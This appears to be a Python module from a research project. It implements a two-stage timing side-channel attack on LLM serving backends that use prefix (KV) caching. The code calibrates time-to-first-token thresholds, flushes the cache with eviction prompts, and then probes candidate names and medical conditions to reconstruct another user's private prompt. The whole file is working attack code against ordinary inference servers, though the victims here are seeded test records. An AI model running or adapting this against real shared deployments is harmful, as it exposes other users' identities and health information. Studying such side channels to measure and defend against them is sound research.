"""
kv_attack.two_stage_reconstructor
===================================
Week 13 — True two-stage adaptive reconstruction algorithm.

This is the empirical realisation of the 12.62× BLQ improvement that was
derived analytically in Week 12 (kv_week12_bits_analysis_final.json).

ALGORITHM OVERVIEW
-------------------
Requires the two-stage template from two_stage_victim_seeder.py where
name and condition occupy separate, non-overlapping KV block regions.

Stage 1 — Name elimination (scans N_NAMES = 100 candidates)
    For each candidate name c_name:
        probe = system_prefix + name_block(c_name) + cond_block(DUMMY)
        if mean_ttft(probe) < T1:          # T1 = 438.8 ms
            name_confirmed = c_name
            break
    Expected queries: E[Q_s1] = (100+1)/2 = 50.5 + 12.6 reseeds = ~63

Stage 2 — Condition scan (scans N_CONDITIONS = 20 candidates)
    For each candidate condition c_cond:
        probe = system_prefix + name_block(confirmed_name) + cond_block(c_cond)
        if mean_ttft(probe) < T2:          # T2 = 177.1 ms
            condition_confirmed = c_cond
            break
    Expected queries: E[Q_s2] = (20+1)/2 = 10.5 + 2.6 reseeds = ~13

Total expected: E[Q] = 63 + 13 + 3 (confirmation) = 79 queries
Total worst-case: Q_max = 125 + 25 + 3 = 153 queries

BLQ COMPARISON
---------------
  Linear (Week 10/12): BLQ_expected = 10.97 / 1000.5 = 0.01096 bits/query
  Adaptive (Week 13) : BLQ_expected = 10.97 /   79.2 = 0.13837 bits/query
  Improvement factor : 12.62×

THRESHOLD DERIVATION
---------------------
From Week 10 empirical measurements (kv_attack_results.json):
  hit_mean  =  90.2 ms   (all 192 blocks hit)
  miss_mean = 613.6 ms   (0 blocks hit)
  delta     = 523.4 ms

  T_S1_HIT (right name, wrong condition — 128/192 blocks hit):
      = miss_mean - (128/192) × delta = 613.6 - 349.6 = 264.0 ms

  T1 = midpoint(miss_mean, T_S1_HIT) = (613.6 + 264.0) / 2 = 438.8 ms
  T2 = midpoint(T_S1_HIT, hit_mean)  = (264.0 +  90.2) / 2 = 177.1 ms
"""

from __future__ import annotations

import json
import math
import random
import uuid
from dataclasses import dataclass, field

import numpy as np
import scipy.stats
from transformers import AutoTokenizer

from kv_attack import (
    FIRST_NAMES, LAST_NAMES, MEDICAL_CONDITIONS,
    N_REPEATS_FAST, N_REPEATS_STAGE1, N_REPEATS_CONFIRM,
    N_TOP_CANDIDATES, RESEED_EVERY, BLOCK_SIZE,
)
from kv_attack.backends.base import BackendClient
from kv_attack.two_stage_victim_seeder import (
    build_two_stage_prompt,
    build_name_block,
    build_condition_block,
    T1_THRESHOLD_MS,
    T2_THRESHOLD_MS,
    T_S1_HIT_MS,
    NAME_BLOCKS,
    COND_BLOCKS,
    _DUMMY_CONDITION,
)
from kv_attack.victim_seeder import build_aligned_system_prompt


# ── Information-theoretic constants ───────────────────────────────────────────

N_NAMES       = len(FIRST_NAMES) * len(LAST_NAMES)   # 100
N_CONDITIONS  = len(MEDICAL_CONDITIONS)               # 20
VOCAB_SIZE    = N_NAMES * N_CONDITIONS                # 2000
H0_BITS       = math.log2(VOCAB_SIZE)                # ≈ 10.97

# Analytical BLQ for the adaptive two-stage algorithm
BLQ_ADAPTIVE_EXPECTED      = H0_BITS / 79.2          # 0.13837
# NOTE (fixed 2026-10-11): this was H0_BITS / 762.4 ("Week 12 baseline"), i.e.
# the mean query count from the 5-victim baseline run (kv_attack_results.json).
# That was correct when written (Week 12, only 5 victims existed yet), but
# Issue #2 later established the n=50 baseline (kv_attack_results_50.json,
# mean_total_api_calls=1302.5) as the canonical comparison point, and this
# constant was never updated to match — so every "improvement factor" computed
# against it was comparing the two-stage n=50 result to a stale, smaller-n,
# apples-to-oranges baseline. Updated to use the n=50 baseline mean.
BLQ_LINEAR_WEEK12_EXPECTED = H0_BITS / 1302.5        # 0.00842 (n=50 baseline, kv_attack_results_50.json)

# Eviction parameters — same victim-structured approach as Week 12
EVICT_N_REQUESTS = 500


# ── Result dataclass ──────────────────────────────────────────────────────────

@dataclass
class TwoStageResult:
    victim_id             : int
    ground_truth          : dict
    recovered             : dict
    token_recovery_rate   : float
    exact_match           : bool
    confirmed_hit         : bool
    total_api_calls       : int
    stage1_api_calls      : int
    stage2_api_calls      : int
    stage1_survivors      : int
    arpt                  : float
    n_name_blocks         : int
    n_cond_blocks         : int
    scan_results_s1       : list = field(default_factory=list)
    scan_results_s2       : list = field(default_factory=list)
    information_theory    : dict = field(default_factory=dict)
    algorithm             : str  = "two_stage_adaptive"
    t1_threshold_ms       : float = T1_THRESHOLD_MS
    t2_threshold_ms       : float = T2_THRESHOLD_MS


# ── Cache eviction (victim-structured, same as Week 12) ───────────────────────

def evict_cache_two_stage(
    backend       : BackendClient,
    system_prefix : str,
    tokenizer     : AutoTokenizer,
) -> int:
    """
    Flush the KV cache using victim-structured eviction prompts that
    target the same APC subtree as the two-stage victim prompts.

    Each eviction prompt uses a UUID name so every block is unique,
    forcing the LRU eviction to displace cached attacker scan blocks.
    500 × (NAME_BLOCKS + COND_BLOCKS) = 500 × 192 = 96,000 unique blocks
    → ~2.1× cache capacity → guaranteed full flush.
    """
    calls = 0
    for i in range(EVICT_N_REQUESTS):
        evict_name = f"EVICT{uuid.uuid4().hex}"
        prompt = build_two_stage_prompt(
            system_prefix, evict_name, "1900-01-01", "unknown", tokenizer
        )
        try:
            backend.measure_ttft(prompt)
            calls += 1
        except Exception as exc:
            if i < 3:
                print(f"[evict_v2] WARNING: request {i} failed: {exc}")
    return calls


# ── Name list & condition list builders ───────────────────────────────────────

def _shuffled_names(seed: int) -> list[str]:
    names = [f"{f} {l}" for f in FIRST_NAMES for l in LAST_NAMES]
    rng   = random.Random(seed)
    rng.shuffle(names)
    return names


def _shuffled_conditions(seed: int) -> list[str]:
    conds = list(MEDICAL_CONDITIONS)
    rng   = random.Random(seed)
    rng.shuffle(conds)
    return conds


# ── Information-theoretic metrics ─────────────────────────────────────────────

def _compute_it_metrics(
    total_calls  : int,
    s1_calls     : int,
    s2_calls     : int,
    t1_ms_used   : float | None = None,
    t2_ms_used   : float | None = None,
) -> dict:
    blq_empirical = H0_BITS / max(total_calls, 1)
    return {
        "vocab_size"               : VOCAB_SIZE,
        "prior_entropy_bits"       : round(H0_BITS, 4),
        "h_after_stage1_bits"      : round(math.log2(N_CONDITIONS), 4),  # 4.32 bits
        "h_after_stage2_bits"      : 0.0,
        "total_api_calls"          : total_calls,
        "stage1_api_calls"         : s1_calls,
        "stage2_api_calls"         : s2_calls,
        "bits_leaked_per_query"    : round(blq_empirical, 6),
        "blq_adaptive_theoretical" : round(BLQ_ADAPTIVE_EXPECTED, 6),
        "blq_linear_week12"        : round(BLQ_LINEAR_WEEK12_EXPECTED, 6),
        "improvement_vs_linear"    : round(blq_empirical / BLQ_LINEAR_WEEK12_EXPECTED, 4),
        # Fixed 2026-10-15: these used to be the hardcoded module-level
        # T1_THRESHOLD_MS/T2_THRESHOLD_MS constants from
        # two_stage_victim_seeder.py (438.8/177.1 — stale analytical
        # estimates from before calibration existed), regardless of what
        # threshold the calibration step actually computed and passed into
        # this specific run. That made every per-victim record's nested
        # information_theory block silently wrong whenever the real
        # calibrated threshold differed from the old analytical guess (it
        # always does, by 100s of ms, since the calibrated value is
        # empirical and varies run to run — e.g. the 2026-10-15 50-victim
        # rerun actually used 492.5/162.8 ms, not 438.8/177.1). Now threaded
        # through from the real t1_ms/t2_ms the attack was actually run with.
        "t1_threshold_ms"          : t1_ms_used if t1_ms_used is not None else T1_THRESHOLD_MS,
        "t2_threshold_ms"          : t2_ms_used if t2_ms_used is not None else T2_THRESHOLD_MS,
        "t1_threshold_analytical_ms": T1_THRESHOLD_MS,
        "t2_threshold_analytical_ms": T2_THRESHOLD_MS,
        "note": (
            "True two-stage adaptive (Week 13). Stage 1 probes 100 names "
            "(expected ~50 queries) using the name-only block region. "
            "Stage 2 probes 20 conditions (expected ~10 queries). "
            "BLQ theoretical = 10.97 / 79.2 = 0.1384. "
            "Improvement vs linear Week 12 = BLQ_empirical / BLQ_linear_week12. "
            "t1_threshold_ms/t2_threshold_ms are the REAL calibrated "
            "thresholds this run actually used; the _analytical_ms fields "
            "are the fixed theoretical estimates for reference only."
        ),
    }


# ── Calibration (two thresholds) ──────────────────────────────────────────────

def calibrate_two_stage(
    backend            : BackendClient,
    tokenizer          : AutoTokenizer,
    system_prefix      : str,
    victim_record      : dict,
    n_samples          : int = 200,
) -> dict:
    """
    Calibrate both T1 and T2 thresholds empirically.

    Three TTFT distributions are measured:
      HIT    : correct name  + correct condition  — all 192 blocks cached
      S1_HIT : correct name  + unique wrong cond  — 128 name blocks cached,
                                                    64 condition blocks MISSED
      MISS   : unique wrong name + anything       — 0 blocks cached

    T1 = Youden-J optimal separator between MISS and S1_HIT (name gate)
    T2 = Youden-J optimal separator between S1_HIT and HIT  (condition gate)

    CRITICAL IMPLEMENTATION NOTES
    ------------------------------
    For the HIT distribution: repeat the same hit_prompt N times — all N
    calls hit the cache ✓.

    For the S1_HIT distribution: each sample MUST use a DIFFERENT wrong
    condition token so that the condition block's hash is unique per call.
    Without this, the first call caches the condition block and all
    subsequent calls produce full hits (~80 ms) instead of the partial hit
    (~264 ms) we need. Fix: append a unique UUID suffix to the dummy
    condition for every sample.

    For the MISS distribution: each sample MUST use a DIFFERENT wrong name
    so the name block hash is unique per call. Without this, the first call
    caches the miss prompt and all subsequent calls return cache hits.
    Fix: use a UUID-based name for every sample (same pattern as the linear
    calibrator's miss_prompt_factory in attacker.py).

    SEPARABILITY GUARD
    ------------------
    After measuring, all three KS p-values are checked:
      ks_hit_vs_miss   — must be < KS_ALPHA (should always pass)
      ks_s1hit_vs_miss — must be < KS_ALPHA (validates the intermediate level)
      ks_hit_vs_s1hit  — must be < KS_ALPHA (validates Stage 2 is feasible)

    If ks_s1hit_vs_miss or ks_hit_vs_s1hit fail, the intermediate TTFT level
    does NOT exist on this model/template combination. The harness should fall
    back to the linear attack (adaptive_reconstructor) instead of proceeding
    with broken thresholds.
    """
    import uuid as _uuid

    gt        = victim_record["ground_truth"]
    true_name = gt["name"]
    true_cond = gt["condition"]
    true_dob  = gt["dob"]

    # ── HIT samples: same prompt repeated N times — all N are cache hits ──────
    hit_prompt = build_two_stage_prompt(
        system_prefix, true_name, true_dob, true_cond, tokenizer
    )
    print(f"[calibrate_v2] Measuring {n_samples} HIT samples "
          f"(192 blocks, same prompt repeated) ...")
    hit_ttfts = backend.measure_ttft_repeated(hit_prompt, n=n_samples)

    # ── S1_HIT samples: right name + UNIQUE wrong condition each call ─────────
    # Appending a unique hex suffix keeps the name block hash identical
    # (same true_name) while making the condition block hash unique on every
    # call, so the condition blocks never accumulate in cache.
    print(f"[calibrate_v2] Measuring {n_samples} S1_HIT samples "
          f"(128 name blocks hit, 64 cond blocks miss — unique dummy cond each call) ...")
    s1_hit_ttfts = np.array([
        backend.measure_ttft(
            build_two_stage_prompt(
                system_prefix, true_name, true_dob,
                f"{_DUMMY_CONDITION}_{_uuid.uuid4().hex[:8]}",  # unique each call
                tokenizer, use_dummy_cond=False,  # use the passed condition, not hardcoded
            )
        )
        for _ in range(n_samples)
    ])

    # ── MISS samples: unique wrong name each call ──────────────────────────────
    # Same pattern as miss_prompt_factory() in attacker.py. The UUID prefix
    # guarantees block N is unique per call → never cached → always a cold miss.
    print(f"[calibrate_v2] Measuring {n_samples} MISS samples "
          f"(0 blocks hit — unique UUID name each call) ...")
    miss_ttfts = np.array([
        backend.measure_ttft(
            build_two_stage_prompt(
                system_prefix,
                f"MISS{_uuid.uuid4().hex[:12]}",  # unique name per call
                true_dob, _DUMMY_CONDITION, tokenizer,
            )
        )
        for _ in range(n_samples)
    ])

    # ── Separability checks ───────────────────────────────────────────────────
    KS_ALPHA = 1e-8
    ks_hit_miss,  p_hit_miss  = scipy.stats.ks_2samp(hit_ttfts, miss_ttfts)
    ks_s1_miss,   p_s1_miss   = scipy.stats.ks_2samp(s1_hit_ttfts, miss_ttfts)
    ks_hit_s1,    p_hit_s1    = scipy.stats.ks_2samp(hit_ttfts, s1_hit_ttfts)

    hit_mean  = float(hit_ttfts.mean())
    s1_mean   = float(s1_hit_ttfts.mean())
    miss_mean = float(miss_ttfts.mean())

    print(f"[calibrate_v2] HIT    mean={hit_mean:.1f} ms  std={float(hit_ttfts.std()):.1f} ms")
    print(f"[calibrate_v2] S1_HIT mean={s1_mean:.1f} ms  std={float(s1_hit_ttfts.std()):.1f} ms  "
          f"(analytical: {T_S1_HIT_MS:.1f} ms)")
    print(f"[calibrate_v2] MISS   mean={miss_mean:.1f} ms  std={float(miss_ttfts.std()):.1f} ms")
    print(f"[calibrate_v2] KS hit/miss:   stat={ks_hit_miss:.4f}  p={p_hit_miss:.2e}")
    print(f"[calibrate_v2] KS s1/miss:    stat={ks_s1_miss:.4f}  p={p_s1_miss:.2e}")
    print(f"[calibrate_v2] KS hit/s1_hit: stat={ks_hit_s1:.4f}  p={p_hit_s1:.2e}")

    # Guard: the base hit-vs-miss channel must exist
    if p_hit_miss >= KS_ALPHA:
        raise RuntimeError(
            f"[calibrate_v2] FATAL: HIT vs MISS not separable "
            f"(p={p_hit_miss:.2e}). APC may be disabled or victims not seeded."
        )

    # Guard: the intermediate S1_HIT level must exist for the two-stage attack
    # Fixed 2026-10-20: p_s1_miss/p_hit_s1 are numpy float64 (from
    # scipy.stats.ks_2samp), so `<` produces a numpy boolean, not a native
    # Python bool. In recent numpy versions that type's class name is
    # literally "bool" (not the older "bool_"), which made
    # `json.dump(..., default=str)`-style fixes misleading and, worse, broke
    # plain `json.dump()` calls with no default handler at all (e.g.
    # run_load_test_v2.py's checkpoint saves) with "Object of type bool is
    # not JSON serializable" — despite this looking like a native bool
    # everywhere in the code. Cast explicitly so every caller downstream
    # gets a real Python bool, not just the ones with a custom JSON encoder.
    intermediate_feasible = bool((p_s1_miss < KS_ALPHA) and (p_hit_s1 < KS_ALPHA))
    if not intermediate_feasible:
        # Don't raise — let the harness decide whether to fall back.
        # The 'feasible' flag in the return dict signals the harness.
        print(
            f"[calibrate_v2] WARNING: Intermediate S1_HIT level NOT separable. "
            f"p_s1_miss={p_s1_miss:.2e}, p_hit_s1={p_hit_s1:.2e}. "
            f"The two-stage speedup is NOT achievable on this model/template. "
            f"Fall back to linear_early_exit (adaptive_reconstructor)."
        )

    # ── Youden-J thresholds ───────────────────────────────────────────────────
    def youden_threshold(pos: np.ndarray, neg: np.ndarray) -> float:
        """Youden-J optimal threshold separating pos (hits) from neg (misses)."""
        all_v  = np.concatenate([pos, neg])
        labels = np.concatenate([np.ones(len(pos)), np.zeros(len(neg))])
        order  = np.argsort(all_v)
        sv     = all_v[order]
        sl     = labels[order]
        ch     = np.cumsum(sl)
        cm     = np.cumsum(1 - sl)
        th     = int(ch[-1]); tm = int(cm[-1])
        sens   = ch[:-1] / th
        spec   = 1.0 - cm[:-1] / tm
        j      = sens + spec - 1.0
        idx    = int(np.argmax(j))
        return float((sv[idx] + sv[idx + 1]) / 2.0)

    t1 = youden_threshold(s1_hit_ttfts, miss_ttfts)    # S1_HIT is positive; MISS is negative
    t2 = youden_threshold(hit_ttfts,    s1_hit_ttfts)  # HIT is positive; S1_HIT is negative

    print(f"[calibrate_v2] T1 (name gate)      = {t1:.1f} ms  "
          f"(analytical: {T1_THRESHOLD_MS:.1f} ms)")
    print(f"[calibrate_v2] T2 (condition gate)  = {t2:.1f} ms  "
          f"(analytical: {T2_THRESHOLD_MS:.1f} ms)")
    if intermediate_feasible:
        print(f"[calibrate_v2] ✓ Two-stage attack is feasible on this configuration.")
    else:
        print(f"[calibrate_v2] ✗ Two-stage attack NOT feasible. "
              f"Use linear_early_exit instead.")

    return {
        "t1_threshold_ms"        : round(t1, 4),
        "t2_threshold_ms"        : round(t2, 4),
        "intermediate_feasible"  : intermediate_feasible,
        "hit_mean_ms"            : round(hit_mean, 4),
        "hit_std_ms"             : round(float(hit_ttfts.std()), 4),
        "s1_hit_mean_ms"         : round(s1_mean, 4),
        "s1_hit_std_ms"          : round(float(s1_hit_ttfts.std()), 4),
        "miss_mean_ms"           : round(miss_mean, 4),
        "miss_std_ms"            : round(float(miss_ttfts.std()), 4),
        "ks_hit_vs_miss"         : {"stat": round(float(ks_hit_miss), 6), "p": float(p_hit_miss)},
        "ks_s1hit_vs_miss"       : {"stat": round(float(ks_s1_miss),  6), "p": float(p_s1_miss)},
        "ks_hit_vs_s1hit"        : {"stat": round(float(ks_hit_s1),   6), "p": float(p_hit_s1)},
        "t1_analytical_ms"       : T1_THRESHOLD_MS,
        "t2_analytical_ms"       : T2_THRESHOLD_MS,
        "s1_hit_analytical_ms"   : T_S1_HIT_MS,
        # Added 2026-10-18 (Issue #5 fix): the raw per-sample TTFT arrays were
        # always computed above (hit_ttfts/s1_hit_ttfts/miss_ttfts) but never
        # returned — only their means/stds were. That meant no caller could
        # compute ROC-AUC/TPR@FPR from real data; run_load_test_v2.py's real
        # backend path (_run_real_load_level) never computed these metrics at
        # all, while the files cited as "real" ROC-AUC evidence for L1/L4
        # (load-test-2026-09-15-963f972a.json, load-test-2026-09-14-8b003a55.json)
        # turned out to be backend="mock" (simulated), not real measurements.
        "hit_ttfts_ms"           : [round(float(x), 4) for x in hit_ttfts],
        "s1_hit_ttfts_ms"        : [round(float(x), 4) for x in s1_hit_ttfts],
        "miss_ttfts_ms"          : [round(float(x), 4) for x in miss_ttfts],
    }


# ── Main reconstruction ───────────────────────────────────────────────────────

def reconstruct_victim_two_stage(
    backend        : BackendClient,
    tokenizer      : AutoTokenizer,
    system_prefix  : str,
    t1_ms          : float,
    t2_ms          : float,
    victim_record  : dict,
    candidate_seed : int = 0,
    raw_probe_log_path: str | None = None,
    run_id             : str | None = None,
) -> TwoStageResult:
    """
    Recover one victim's (name, condition) using the true two-stage adaptive
    algorithm against the separated name/condition block template.

    Parameters
    ----------
    t1_ms : Stage 1 threshold (name gate). From calibrate_two_stage().
    t2_ms : Stage 2 threshold (condition gate). From calibrate_two_stage().
    raw_probe_log_path : optional path to a JSONL file. If given, every single
        probe (both stages, not just the top-3 kept in TwoStageResult) is
        appended as one JSON line, in the schema requested in Issue #2:
        run_id, victim, stage, candidate, truth, probe_index, TTFT,
        predicted_cache_state. Previously this per-probe data existed only in
        memory (s1_log/s2_log below) and was discarded after truncating to
        the top 3 candidates — see claim_evidence_matrix.md's Issue #2 note
        and the week13_harness.py `_save_partial`/final-write functions,
        which both sliced `[:3]` and threw the rest away. Fixed 2026-10-11.
        Writes are flushed after every line so partial data survives a crash,
        consistent with how oracle.jsonl/trials.jsonl are written elsewhere
        in this project.
    """
    gt        = victim_record["ground_truth"]
    victim_id = victim_record["victim_id"]
    dob       = gt["dob"]

    _raw_fh = open(raw_probe_log_path, "a") if raw_probe_log_path else None

    def _log_probe(stage: int, probe_idx: int, candidate: str, truth: str,
                    ttft_ms: float, is_hit: bool) -> None:
        if _raw_fh is None:
            return
        # predicted_cache_state: this project's cache has 3 levels (full hit,
        # S1-hit/partial, full miss), but a single stage's gate only tells us
        # "below this stage's threshold or not" — label accordingly rather
        # than overclaiming a 3-way classification from a 2-way gate.
        state = "below_threshold (candidate accepted)" if is_hit else "above_threshold (candidate rejected)"
        _raw_fh.write(json.dumps({
            "run_id": run_id,
            "victim": victim_id,
            "stage": stage,
            "probe_index": probe_idx,
            "candidate": candidate,
            "truth": truth,
            "ttft_ms": ttft_ms,
            "predicted_cache_state": state,
        }) + "\n")
        _raw_fh.flush()

    # ── Stage 1: Name elimination ─────────────────────────────────────────────
    names      = _shuffled_names(seed=candidate_seed)
    s1_calls   = 0
    s1_log     : list[dict] = []
    confirmed_name : str | None = None

    print(f"[reconstructor_v2] Victim {victim_id}: "
          f"Stage 1 — scanning {len(names)} names (T1={t1_ms:.1f} ms) ...")

    for probe_idx, cand_name in enumerate(names):

        # Reseed victim's full prompt to keep blocks fresh in LRU
        # Stage 1 reseed: send the FULL victim prompt (correct name + correct condition).
        # Do NOT use victim_record["stage1_probe"] — that uses use_dummy_cond=True which
        # hardcodes "diabetes" as the condition. Reseeding with "diabetes" accumulates
        # diabetes condition blocks in the cache, causing Stage 2 to find "diabetes" as
        # a spurious full HIT before the victim's real condition is ever encountered.
        # Using the full prompt keeps the CORRECT condition in cache for Stage 2.
        if probe_idx > 0 and probe_idx % RESEED_EVERY == 0:
            try:
                backend.measure_ttft(victim_record["prompt"])
                s1_calls += 1
            except Exception as exc:
                print(f"[reconstructor_v2] WARNING: Stage 1 reseed failed: {exc}")

        # Stage 1 probe: name block + UNIQUE dummy condition block.
        # CRITICAL: must use a unique dummy condition per probe, not the
        # fixed _DUMMY_CONDITION. If the same dummy condition is reused,
        # its filler blocks (blocks N+129..N+191) get cached after the
        # first probe — subsequent probes then HIT those cached condition
        # blocks regardless of the candidate name, making Stage 1 useless.
        # Fix: append a unique hex suffix so each probe's condition block
        # has a unique hash, guaranteeing a cold miss every time.
        unique_dummy = f"{_DUMMY_CONDITION}_{uuid.uuid4().hex[:8]}"
        probe = build_two_stage_prompt(
            system_prefix, cand_name, dob, unique_dummy, tokenizer,
            use_dummy_cond=False,   # use the passed unique condition, not the hardcoded one
        )
        # Stage 1 probe: ALWAYS measure with N=1 (single call).
        # Cache timing oracles require the FIRST TTFT — that is the cold-miss
        # measurement. If N>1, call 1 caches the probe, and calls 2..N are
        # always cache hits (~182 ms). The mean then collapses to
        # (MISS + HIT + HIT...) / N ≈ 635 ms for ALL candidates — both
        # correct and wrong names return the same averaged value, making
        # Stage 1 unable to distinguish anything.
        # N_REPEATS_CONFIRM (=3) is correct for confirming a known HIT
        # (same prompt, expect consistent fast TTFT). N=1 is correct here.
        mean_ttft  = backend.measure_ttft(probe)
        s1_calls  += 1

        is_s1_hit = bool(mean_ttft < t1_ms)
        s1_log.append({
            "name"     : cand_name,
            "mean_ttft": round(mean_ttft, 3),
            "is_s1_hit": is_s1_hit,
        })
        _log_probe(stage=1, probe_idx=probe_idx, candidate=cand_name,
                   truth=gt["name"], ttft_ms=round(mean_ttft, 3), is_hit=is_s1_hit)

        if is_s1_hit:
            print(f"[reconstructor_v2] Victim {victim_id}: "
                  f"Stage 1 HIT at probe {probe_idx+1}/{len(names)} — "
                  f"name='{cand_name}'  TTFT={mean_ttft:.1f} ms")
            confirmed_name = cand_name
            break

    # Stage 1 fallback: pick lowest TTFT name if no hit
    if confirmed_name is None:
        best = min(s1_log, key=lambda x: x["mean_ttft"])
        confirmed_name = best["name"]
        print(f"[reconstructor_v2] Victim {victim_id}: "
              f"Stage 1 NO HIT — fallback to best guess '{confirmed_name}' "
              f"(TTFT={best['mean_ttft']:.1f} ms)")

    # ── Stage 2: Condition scan ───────────────────────────────────────────────
    conditions         = _shuffled_conditions(seed=candidate_seed)
    s2_calls           = 0
    s2_log             : list[dict] = []
    confirmed_condition: str | None = None

    print(f"[reconstructor_v2] Victim {victim_id}: "
          f"Stage 2 — scanning {len(conditions)} conditions "
          f"for name='{confirmed_name}' (T2={t2_ms:.1f} ms) ...")

    for probe_idx, cand_cond in enumerate(conditions):

        # Reseed victim's full prompt periodically
        if probe_idx > 0 and probe_idx % RESEED_EVERY == 0:
            try:
                backend.measure_ttft(victim_record["prompt"])
                s2_calls += 1
            except Exception as exc:
                print(f"[reconstructor_v2] WARNING: Stage 2 reseed failed: {exc}")

        probe = build_two_stage_prompt(
            system_prefix, confirmed_name, dob, cand_cond, tokenizer
        )
        mean_ttft  = backend.measure_mean_ttft(probe, n=N_REPEATS_FAST)
        s2_calls  += N_REPEATS_FAST

        is_s2_hit = bool(mean_ttft < t2_ms)
        s2_log.append({
            "condition": cand_cond,
            "mean_ttft": round(mean_ttft, 3),
            "is_s2_hit": is_s2_hit,
        })
        _log_probe(stage=2, probe_idx=probe_idx, candidate=cand_cond,
                   truth=gt["condition"], ttft_ms=round(mean_ttft, 3), is_hit=is_s2_hit)

        if is_s2_hit:
            print(f"[reconstructor_v2] Victim {victim_id}: "
                  f"Stage 2 HIT at probe {probe_idx+1}/{len(conditions)} — "
                  f"condition='{cand_cond}'  TTFT={mean_ttft:.1f} ms")
            confirmed_condition = cand_cond
            break

    # Stage 2 fallback: no probe crossed t2_ms → take the condition with the
    # lowest observed TTFT as the best guess. This is statistically correct if
    # the TTFT distributions are separable (condition gate works); if they are
    # not separable, the fallback is a random guess and success_rate will be low.
    # The feasibility guard in week13_harness should have caught this case first.
    if confirmed_condition is None:
        best = min(s2_log, key=lambda x: x["mean_ttft"])
        confirmed_condition = best["condition"]
        print(f"[reconstructor_v2] Victim {victim_id}: "
              f"Stage 2 NO HIT — fallback to best-TTFT candidate "
              f"'{confirmed_condition}' (mean_ttft={best['mean_ttft']:.1f} ms). "
              f"If this is wrong, T2={t2_ms:.1f} ms may be miscalibrated — "
              f"re-run calibrate_two_stage() with more samples.")

    # ── Confirmation ──────────────────────────────────────────────────────────
    confirm_probe = build_two_stage_prompt(
        system_prefix, confirmed_name, dob, confirmed_condition, tokenizer
    )
    confirmed_hit, conf_ttft = backend.is_cache_hit(
        confirm_probe, t2_ms, n=N_REPEATS_CONFIRM
    )
    confirm_calls = N_REPEATS_CONFIRM

    total_calls = s1_calls + s2_calls + confirm_calls
    status      = "✓ CONFIRMED HIT" if confirmed_hit else "✗ NO HIT"
    print(f"[reconstructor_v2] Victim {victim_id}: {status}  "
          f"name='{confirmed_name}'  cond='{confirmed_condition}'  "
          f"ttft={conf_ttft:.1f} ms  "
          f"total_calls={total_calls} (s1={s1_calls}, s2={s2_calls}, confirm={confirm_calls})")

    # ── Metrics ───────────────────────────────────────────────────────────────
    recovered   = {"name": confirmed_name, "condition": confirmed_condition, "dob": dob}
    evaluated   = ["name", "condition"]
    correct     = sum(1 for k in evaluated if gt.get(k) == recovered.get(k))
    trr         = correct / len(evaluated)
    exact_match = trr == 1.0

    vocab_tokens = max(1, sum(
        len(tokenizer.encode(recovered.get(k, "") or "", add_special_tokens=False))
        for k in evaluated
    ))
    arpt = round(total_calls / vocab_tokens, 2)

    s1_log.sort(key=lambda x: x["mean_ttft"])
    s2_log.sort(key=lambda x: x["mean_ttft"])

    if _raw_fh is not None:
        _raw_fh.close()

    it_metrics = _compute_it_metrics(total_calls, s1_calls, s2_calls,
                                      t1_ms_used=t1_ms, t2_ms_used=t2_ms)

    return TwoStageResult(
        victim_id           = victim_id,
        ground_truth        = gt,
        recovered           = recovered,
        token_recovery_rate = trr,
        exact_match         = exact_match,
        confirmed_hit       = confirmed_hit,
        total_api_calls     = total_calls,
        stage1_api_calls    = s1_calls,
        stage2_api_calls    = s2_calls,
        stage1_survivors    = 1 if confirmed_name else 0,
        arpt                = arpt,
        n_name_blocks       = victim_record.get("n_name_blocks", NAME_BLOCKS),
        n_cond_blocks       = victim_record.get("n_cond_blocks", COND_BLOCKS),
        scan_results_s1     = s1_log[:N_TOP_CANDIDATES],
        scan_results_s2     = s2_log[:N_TOP_CANDIDATES],
        information_theory  = it_metrics,
        algorithm           = "two_stage_adaptive",
        t1_threshold_ms     = t1_ms,
        t2_threshold_ms     = t2_ms,
    )


# ── Aggregate metrics ─────────────────────────────────────────────────────────

def aggregate_two_stage(results: list[TwoStageResult]) -> dict:
    total_calls = [r.total_api_calls for r in results]
    s1_calls    = [r.stage1_api_calls for r in results]
    s2_calls    = [r.stage2_api_calls for r in results]
    blq_list    = [r.information_theory.get("bits_leaked_per_query", 0.0)
                   for r in results]

    mean_calls     = float(np.mean(total_calls))
    mean_blq       = float(np.mean(blq_list))                 # mean of per-victim (H0/calls_i)
    improvement    = mean_blq / BLQ_LINEAR_WEEK12_EXPECTED

    # Added 2026-10-11 (claim_evidence_matrix.md correction pass): `mean_blq`
    # above is the mean of each victim's OWN bits-per-query ratio, which is
    # always >= H0/mean(calls) by Jensen's inequality and gets pulled up by any
    # victim that happens to finish in very few queries. H0/mean(calls) is the
    # more standard, less inflatable definition and is kept alongside rather
    # than replacing `mean_blq`, so existing consumers of this field are
    # unaffected. Use blq_ratio_of_means / blq_improvement_factor_ratio_of_means
    # as the headline number in the paper; report mean_blq only if the
    # definition is stated explicitly.
    blq_ratio_of_means            = H0_BITS / mean_calls
    improvement_ratio_of_means    = blq_ratio_of_means / BLQ_LINEAR_WEEK12_EXPECTED

    budget_points  = [20, 50, 79, 100, 120, 153, 200, 500, 762, 1000, 2000]
    cdf = {
        str(q): round(float(np.mean(np.array(total_calls) <= q)), 4)
        for q in budget_points
    }

    return {
        "algorithm"               : "two_stage_adaptive",
        "n_victims"               : len(results),
        "vocab_size"              : VOCAB_SIZE,
        "prior_entropy_bits"      : round(H0_BITS, 4),
        "mean_total_api_calls"    : round(mean_calls, 2),
        "mean_stage1_api_calls"   : round(float(np.mean(s1_calls)), 2),
        "mean_stage2_api_calls"   : round(float(np.mean(s2_calls)), 2),
        "mean_trr"                : round(float(np.mean([r.token_recovery_rate for r in results])), 4),
        "success_rate"            : round(float(np.mean([r.exact_match for r in results])), 4),
        "confirmed_hit_rate"      : round(float(np.mean([r.confirmed_hit for r in results])), 4),
        "mean_blq"                : round(mean_blq, 6),
        "blq_linear_week12"       : round(BLQ_LINEAR_WEEK12_EXPECTED, 6),
        "blq_improvement_factor"  : round(improvement, 2),
        "blq_ratio_of_means"              : round(blq_ratio_of_means, 6),
        "blq_improvement_factor_ratio_of_means": round(improvement_ratio_of_means, 2),
        "blq_theoretical_adaptive": round(BLQ_ADAPTIVE_EXPECTED, 6),
        "e_q_theoretical"         : 79.2,
        "q_max_theoretical"       : 153,
        "query_budget_cdf"        : cdf,
        "target_trr"              : 0.85,
        "target_sr"               : 0.80,
        "trr_target_met"          : float(np.mean([r.token_recovery_rate for r in results])) >= 0.85,
        "sr_target_met"           : float(np.mean([r.exact_match for r in results])) >= 0.80,
    }